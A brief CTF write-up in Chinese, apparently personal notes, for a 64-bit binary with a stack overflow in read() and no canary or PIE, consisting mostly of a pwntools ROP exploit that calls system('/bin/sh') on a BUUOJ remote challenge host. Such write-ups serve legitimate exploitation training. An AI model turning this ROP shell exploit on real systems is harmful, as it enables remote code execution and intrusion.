


![Pasted image 20260310202610.png](<../pictures/Pasted image 20260310202610.png>)


![Pasted image 20260310202630.png](<../pictures/Pasted image 20260310202630.png>)

- 可以快速定位到read存在栈溢出

由于是64位程序，且无canary和PIE

所以

exp：

```python
from pwn import *

context(arch='amd64', os='linux')

# p = process('./l')
p = remote('node5.buuoj.cn', 28419)
elf = ELF('./l')

p.recvuntil(b'Input:')

rdi_ret = 0x00000000004006b3
ret = 0x00000000004004a1

payload = b'a' * 0x80 + p64(0) + p64(rdi_ret) + p64(next(elf.search('/bin/sh')))
payload += p64(ret) + p64(elf.plt['system'])

p.send(payload)
print(p.recv())

p.interactive()

```